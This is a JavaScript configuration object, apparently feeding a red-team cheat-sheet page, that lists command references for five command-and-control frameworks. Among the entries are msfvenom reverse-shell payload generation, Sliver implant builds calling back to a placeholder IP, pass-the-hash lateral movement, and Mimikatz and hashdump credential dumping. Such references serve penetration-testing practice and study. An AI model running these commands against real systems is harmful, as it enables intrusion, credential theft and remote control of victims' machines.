const toolsC2Config = {
  "background": "../assets/images/atlantis.png",
  "tools":
  [
    {
      "id": "cobalt",
      "name": "Cobalt Strike",
      "desc": "Commercial C2 used in real engagements",
      "lines": [
        {
          "c": "---- Common (licensed) -----"
        },
        "[Start team server] — ./teamserver <IP> password",
        "[Connect client] — Cobalt Strike client > Connect > <IP>:50050",
        {
          "c": "---- Listeners & Payloads -----"
        },
        "[Add listener] — Cobalt Strike > Listeners > Add (HTTP/HTTPS beacon)",
        "[Generate stager] — Attacks > Packages > Windows Executable (S)",
        "[Scripted web delivery] — Attacks > Web Drive-by > Scripted Web Delivery",
        {
          "c": "---- Post-exploitation -----"
        },
        "[Spawn beacon] — beacon> spawn <listener>",
        "[Pass the hash] — beacon> jump psexec64 <IP> <listener>",
        "[Mimikatz] — beacon> mimikatz sekurlsa::logonpasswords"
      ]
    },
    {
      "id": "sliver",
      "name": "Sliver",
      "desc": "Modern open-source C2 framework",
      "lines": [
        {
          "c": "---- Common -----"
        },
        "[Start server] — sliver-server",
        "[Generate implant] — generate --http <IP> --save /tmp/implant",
        "[Start HTTP(S) listener] — http --lport 443",
        {
          "c": "---- Sessions -----"
        },
        "[List sessions] — sessions",
        "[Interact] — use <SESSION_ID>",
        "[Shell] — shell",
        {
          "c": "---- Post-exploitation -----"
        },
        "[Process list] — ps",
        "[Port forward] — portfwd add --remote <IP>:3389 --bind 127.0.0.1:3389",
        "[Install extension (BOF)] — armory install <extension>"
      ]
    },
    {
      "id": "mythic",
      "name": "Mythic",
      "desc": "Modular C2 with multiple agents",
      "lines": [
        {
          "c": "---- Common -----"
        },
        "[Start server] — sudo ./mythic-cli start",
        "[Check status] — sudo ./mythic-cli status",
        "[Install agent] — sudo ./mythic-cli install github <agent-repo-url>",
        {
          "c": "---- Payloads -----"
        },
        "[Build payload] — Web UI > Payloads > New Payload",
        "[Configure C2 profile] — Web UI > C2 Profiles > http",
        {
          "c": "---- Ops -----"
        },
        "[View callbacks] — Web UI > Active Callbacks",
        "[Task agent] — Web UI > Callback console > shell whoami"
      ]
    },
    {
      "id": "covenant",
      "name": "Covenant",
      "desc": ".NET-based C2 for Windows environments",
      "lines": [
        {
          "c": "---- Common -----"
        },
        "[Start Covenant] — dotnet Covenant.dll",
        "[Create HTTP listener] — Web UI > Listeners > Create HTTP Listener",
        {
          "c": "---- Launchers -----"
        },
        "[Generate launcher] — Web UI > Launchers > Binary / PowerShell / MSBuild",
        "[Host launcher] — Web UI > Launchers > Host",
        {
          "c": "---- Grunts (agents) -----"
        },
        "[List grunts] — Web UI > Grunts",
        "[Interact] — Web UI > Grunts > Interact > shell whoami",
        "[Elevate] — Web UI > Grunts > Tasks > Elevate"
      ]
    },
    {
      "id": "metasploit",
      "name": "Metasploit",
      "desc": "Exploit framework with Meterpreter sessions",
      "lines": [
        {
          "c": "---- Common -----"
        },
        "[Launch console] — msfconsole",
        "[Multi-handler] — use exploit/multi/handler",
        "[Search module] — search type:exploit <keyword>",
        {
          "c": "---- Payloads -----"
        },
        "[Generate payload] — msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<IP> LPORT=4444 -f exe -o payload.exe",
        "[Set options] — set LHOST <IP>; set LPORT 4444; set PAYLOAD windows/x64/meterpreter/reverse_tcp",
        "[Run (background)] — exploit -j",
        {
          "c": "---- Meterpreter -----"
        },
        "[System info] — sysinfo",
        "[Migrate process] — migrate <PID>",
        "[Dump hashes] — hashdump",
        "[Pivot / route] — run autoroute -s 10.0.0.0/24"
      ]
    }
  ]
};
